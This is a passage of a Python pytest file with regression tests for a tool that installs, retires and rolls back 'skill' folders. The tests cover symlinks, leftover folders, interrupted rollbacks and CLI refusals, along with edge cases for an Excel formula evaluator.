        with pytest.raises(Unsupported):
            ev("=A1+0", {"A1": v})
    with pytest.raises(Unsupported):
        ev("=SUBTOTAL(9,A1:A2)", {"A1": 1, "A2": "=SUBTOTAL(9,A1)"})


# ------------------------------------------------------------------ final audit (loop 10) regressions
@pytest.mark.parametrize("order", ["sub-via-link-first", "pack-first"])
def test_nested_skill_through_a_symlinked_skill_folder_is_one_place(tmp_path: Path, order: str) -> None:
    """A8-G-1: skills/pack is a symlink to ~/code/pack (a linked checkout); a plan on skills/pack/sub and one on
    ~/code/pack overlap: the older one is refused while the newer is open; newest first restores everything."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    real = make_skill(tmp_path / "code", "pack", body="ORIGINAL PACK")
    make_skill(real, "sub", body="ORIGINAL SUB")
    (user / "pack").symlink_to(real, target_is_directory=True)
    h_pack = frontmatter.tree_hash(real)
    conn = db.connect()
    via_link = user / "pack" / "sub"
    if order == "sub-via-link-first":
        a = _replace_at(conn, tmp_path, via_link, make_skill(tmp_path / "c1", "s1", body="CAND SUB"))
        b = _replace_at(conn, tmp_path, real, make_skill(tmp_path / "c2", "p2", body="CAND PACK"))
    else:
        a = _replace_at(conn, tmp_path, real, make_skill(tmp_path / "c2", "p2", body="CAND PACK"))
        make_skill(real, "sub", body="NEW SUB IN CANDIDATE")
        b = _replace_at(conn, tmp_path, via_link, make_skill(tmp_path / "c1", "s1", body="CAND SUB"))
    with pytest.raises(apply.ApplyError, match=f"roll back {b.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    apply.rollback(conn, b.plan_id)
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(real) == h_pack


def test_empty_folder_left_by_a_rolled_back_install_does_not_block_a_restore(tmp_path: Path) -> None:
    """A8-G-2: retire pack, fresh-install 'sub' into pack (creating an empty pack/), roll back the install: the
    empty pack/ it leaves does not block restoring the retired pack."""
    from skillmatchup import apply
    user, sub = _pack(tmp_path)
    pack = sub.parent
    h_pack = frontmatter.tree_hash(pack)
    conn = db.connect()
    r = apply.make_retire_plan(conn, pack, reason="old")
    apply.apply(conn, r.plan_id)
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    i = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=pack, current_dir=None,
                        skill_name="sub", evidence=None)
    apply.apply(conn, i.plan_id, accept_manual=True)
    apply.rollback(conn, i.plan_id)
    # the open retire still needs pack/, so the install's rollback leaves it, empty (A8-I-1)
    assert pack.is_dir() and not any(pack.iterdir())
    apply.rollback(conn, r.plan_id)
    assert frontmatter.tree_hash(pack) == h_pack


def test_apply_and_rollback_keep_the_folder_names_spelling(tmp_path: Path) -> None:
    """A8-G-3: --current spelled skills/PACK for the folder `pack` keeps the name `pack` through apply+rollback."""
    from skillmatchup import apply
    user = _user(tmp_path)
    cur = make_skill(user, "pack", body="ORIGINAL")
    if not (user / "PACK").exists():
        pytest.skip("case-sensitive volume")
    conn = db.connect()
    p = _replace_at(conn, tmp_path, user / "PACK", make_skill(tmp_path / "c", "cand", body="NEW"))
    apply.rollback(conn, p.plan_id)
    assert [x.name for x in user.iterdir()] == ["pack"] and "ORIGINAL" in (cur / "SKILL.md").read_text()
    r = apply.make_retire_plan(conn, user / "PACK", reason="old")
    apply.apply(conn, r.plan_id)
    apply.rollback(conn, r.plan_id)
    assert [x.name for x in user.iterdir()] == ["pack"]


# ------------------------------------------------------------------ final audit (loop 11) regressions
@pytest.mark.parametrize("leftover", ["two-levels", "ds-store"])
def test_folders_left_by_a_nested_install_or_finder_do_not_block_a_restore(tmp_path: Path, leftover: str) -> None:
    """A8-H-1: retire pack; a later install creates pack/x/ (or Finder writes pack/.DS_Store after a one-level
    install is rolled back): rolling back the retire still restores pack; the leftovers are set aside, not lost."""
    from skillmatchup import apply
    user, sub = _pack(tmp_path)
    pack = sub.parent
    h_pack = frontmatter.tree_hash(pack)
    conn = db.connect()
    r = apply.make_retire_plan(conn, pack, reason="old")
    apply.apply(conn, r.plan_id)
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    root = pack / "x" if leftover == "two-levels" else pack
    i = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=root, current_dir=None,
                        skill_name="sub", evidence=None)
    apply.apply(conn, i.plan_id, accept_manual=True)
    apply.rollback(conn, i.plan_id)
    if leftover == "ds-store":
        pack.mkdir(exist_ok=True)  # Finder recreates the folder view and writes its .DS_Store
        (pack / ".DS_Store").write_bytes(b"\x00\x00\x00\x01Bud1")
    apply.rollback(conn, r.plan_id)
    assert frontmatter.tree_hash(pack) == h_pack
    if leftover == "ds-store":
        assert list((db.home() / "quarantine").rglob(".DS_Store"))  # set aside, never deleted


# ------------------------------------------------------------------ final audit (loop 12) regressions
def _install(conn: Any, tmp_path: Path, root: Path, name: str) -> Any:
    from skillmatchup import apply
    cand = make_skill(tmp_path / f"c-{name}", f"c-{name}", body=name)
    trust.add(conn, cand, f"https://github.com/x/{name}")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url=f"https://github.com/x/{name}", target_root=root, current_dir=None,
                        skill_name=name, evidence=None)
    apply.apply(conn, p.plan_id, accept_manual=True)
    return p


def test_tidy_never_sets_aside_a_folder_an_open_plan_needs(tmp_path: Path) -> None:
    """A8-I-1: install pack/a (creates pack/), you add pack/x and retire it; rolling back the install first (an
    allowed order: siblings) must not set pack/ aside under the open retire - which then still restores pack/x."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    conn = db.connect()
    a = _install(conn, tmp_path, user / "pack", "a")
    x = make_skill(user / "pack", "x", body="MINE")
    hx = frontmatter.tree_hash(x)
    b = apply.make_retire_plan(conn, x, reason="old")
    apply.apply(conn, b.plan_id)
    apply.rollback(conn, a.plan_id)
    apply.rollback(conn, b.plan_id)
    assert frontmatter.tree_hash(x) == hx
    assert not (user / "pack" / "a").exists()


def test_an_interrupted_tidy_resumes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A8-I-2: Ctrl-C while the rollback sets aside the folders an install created: re-running it finishes the
    job instead of saying 'nothing to roll back' and leaving them behind."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    conn = db.connect()
    p = _install(conn, tmp_path, user / "pack" / "x", "deep")
    real, calls = apply._move, []

    def interrupted(a: Path, b: Path) -> None:
        calls.append(b)
        if "created-folder-" in str(b) and len([c for c in calls if "created-folder-" in str(c)]) == 2:
            raise KeyboardInterrupt
        real(a, b)

    monkeypatch.setattr(apply, "_move", interrupted)
    with pytest.raises(KeyboardInterrupt):
        apply.rollback(conn, p.plan_id)
    monkeypatch.setattr(apply, "_move", real)
    assert (user / "pack").exists()
    msgs = apply.rollback(conn, p.plan_id)
    assert any("set aside the empty folder" in m for m in msgs) and not (user / "pack").exists()
    with pytest.raises(apply.ApplyError, match="nothing to roll back"):
        apply.rollback(conn, p.plan_id)


# ------------------------------------------------------------------ QA loop 8 regressions
def test_evaluator_reversed_ranges_number_and_range_criteria_relative_names_arrays() -> None:
    """Q8-E-1 reversed ranges; Q8-E-2 a number criterion equal to a non-terminating value; Q8-E-3 a one-cell range
    as criteria; Q8-E-4 relative defined names are not judged; Q8-E-5 a single-cell array formula; Q8-E-7 "=" and
    "<>" are complements; Q8-E-8 a negative INDEX, a name scoped to another sheet, SUBTOTAL 100/112."""
    import io

    from openpyxl import load_workbook
    from openpyxl.workbook.defined_name import DefinedName
    from openpyxl.worksheet.formula import ArrayFormula

    from skillmatchup.evals.fxeval import Evaluator, ExcelError, Unsupported

    def ev(formula: Any, cells: dict[str, Any], setup: Any = None, where: str = "Z1") -> Any:
        wb = Workbook()
        ws = wb.active
        assert ws is not None
        ws.title = "S"
        for k, v in cells.items():
            ws[k] = v
        if setup:
            setup(wb, ws)
        ws[where] = formula
        buf = io.BytesIO()
        wb.save(buf)
        wb2 = load_workbook(io.BytesIO(buf.getvalue()))
        r = Evaluator(wb2).cell_value("S", where)
        return r.code if isinstance(r, ExcelError) else r

    nums = {"A2": "k2", "A3": "k3", "A4": "k4", "A5": "k5", "B2": 2, "B3": 3, "B4": 4, "B5": 5}
    assert ev("=SUM(B5:B2)", nums) == 14 and ev("=COUNT(B5:B2)", nums) == 4
    assert ev('=VLOOKUP("k3",A5:B2,2,FALSE)', nums) == 3 and ev("=INDEX(B5:B2,1)", nums) == 2
    thirds = {"A2": "=1/3", "A3": "=2/3", "B2": 10, "B3": 20, "C1": "=1/3"}
    assert ev("=COUNTIF(A2:A3,C1)", thirds) == 1 and ev("=SUMIF(A2:A3,C1,B2:B3)", thirds) == 10
    assert ev("=SUMIFS(B2:B3,A2:A3,1/3)", thirds) == 10
    abc = {"A2": "a", "A3": "b", "A4": "a", "B2": 1, "B3": 2, "B4": 3, "D2": "a", "D3": "b"}
    assert ev("=COUNTIF(A2:A4,D2:D2)", abc) == 2
    with pytest.raises(Unsupported):
        ev("=SUMIF(A2:A4,D2:D3,B2:B4)", abc)

    def relative(wb: Any, ws: Any) -> None:
        wb.defined_names["Rate"] = DefinedName("Rate", attr_text="S!B1")

    def absolute(wb: Any, ws: Any) -> None:
        wb.defined_names["Rate"] = DefinedName("Rate", attr_text="S!$B$1")

    with pytest.raises(Unsupported):
        ev("=400*Rate", {"B1": 0.0825}, relative)
    assert ev("=400*Rate", {"B1": 0.0825}, absolute) == pytest.approx(33.0)
    assert ev(ArrayFormula("B12", "=SUM(B2:B5)"), nums, where="B12") == 14
    blanks = {"A2": "k2", "A3": "k3", "A4": "k4", "A5": '=""'}
    assert ev('=COUNTIF(A2:A6,"=")', blanks) + ev('=COUNTIF(A2:A6,"<>")', blanks) == 5
    assert ev("=INDEX(B2:B5,-1)", nums) == "#VALUE!"
    for fn in (100, 112):
        assert ev(f"=SUBTOTAL({fn},B2:B5)", nums) == "#VALUE!"

    def scoped_elsewhere(wb: Any, ws: Any) -> None:
        other = wb.create_sheet("A")
        other.defined_names["X"] = DefinedName("X", attr_text="A!$A$1")
        wb.defined_names["X"] = DefinedName("X", attr_text="S!$B$2")

    with pytest.raises(Unsupported):
        ev("=X*10", nums, scoped_elsewhere)


def test_pattern_checks_handle_sheet_names_with_quotes_and_dots_and_array_formulas() -> None:
    """Q8-E-8 (b): an apostrophe or a dot in a sheet name; Q8-E-5: an array formula is a formula."""
    from openpyxl.worksheet.formula import ArrayFormula

    from skillmatchup.evals.checks import _norm_formula, formula_text, is_formula
    assert _norm_formula("='Bob''s Data'!A1+1", "Calc") == "=BOB'SDATA!A1+1"
    assert _norm_formula("=v1.2!A1", "Sheet") == "=V1.2!A1"  # 'v1.2' ends in '2', not a qualifier of Sheet
    af = ArrayFormula("B12", "=SUM(B2:B11)")
    assert is_formula(af) and formula_text(af) == "=SUM(B2:B11)"


# ------------------------------------------------------------------ final audit (loop 13) regressions
def test_a_folder_left_for_another_plan_is_tidied_once_that_plan_is_rolled_back(tmp_path: Path) -> None:
    """A8-J-1: install A creates pack/ for pack/a; install B adds pack/b; rolling back A first must leave pack/
    (B needs it), and rolling back B then tidies pack/ too: the tree ends exactly as it started."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    conn = db.connect()
    a = _install(conn, tmp_path, user / "pack", "a")
    b = _install(conn, tmp_path, user / "pack", "b")
    apply.rollback(conn, a.plan_id)
    assert (user / "pack" / "b").is_dir()
    apply.rollback(conn, b.plan_id)
    assert list(user.iterdir()) == []


# ------------------------------------------------------------------ final security re-audit regressions
def test_a_folder_you_make_later_at_a_tidied_path_is_never_moved(tmp_path: Path) -> None:
    """S8-D-1: plan Z created team/ and its rollback set it aside; you then make your own team/newskill/scripts/
    (still empty): rolling back an unrelated plan Y leaves your folders alone."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    conn = db.connect()
    z = _install(conn, tmp_path, user / "team", "a")
    apply.rollback(conn, z.plan_id)
    assert not (user / "team").exists()
    (user / "team" / "newskill" / "scripts").mkdir(parents=True)
    y = _install(conn, tmp_path, user, "other")
    msgs = apply.rollback(conn, y.plan_id)
    assert (user / "team" / "newskill" / "scripts").is_dir()
    assert not any("team" in m for m in msgs)


def test_a_refused_install_creates_no_folders(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """S8-D-2: an install refused by the same-volume check says 'nothing was changed' - and has created nothing."""
    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    conn = db.connect()
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user / "deep" / "er", current_dir=None,
                        skill_name="a", evidence=None)
    real = apply._dev
    monkeypatch.setattr(apply, "_dev", lambda q: real(q) + (1 if str(q).startswith(str(user)) else 0))
    with pytest.raises(apply.ApplyError, match="nothing was changed"):
        apply.apply(conn, p.plan_id, accept_manual=True)
    assert not (user / "deep").exists()


# ------------------------------------------------------------------ final product re-audit regressions
def test_apply_of_an_applied_or_rolled_back_plan_refuses_before_asking(
        tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P8-D-2: no plan shown, no question, one line that says to make a new plan - and exit 2."""
    from skillmatchup import apply, cli
    user = _user(tmp_path)
    s = make_skill(user / "old", "old")
    conn = db.connect()
    p = apply.make_retire_plan(conn, s, "t")
    apply.apply(conn, p.plan_id)
    for step in ("applied", "rolled back"):
        assert cli.main(["apply", p.plan_id, "--yes"]) == 2
        err = capsys.readouterr()
        assert "about to apply" not in err.out and "make a new one" in err.err and step in err.err
        if step == "applied":
            apply.rollback(conn, p.plan_id)
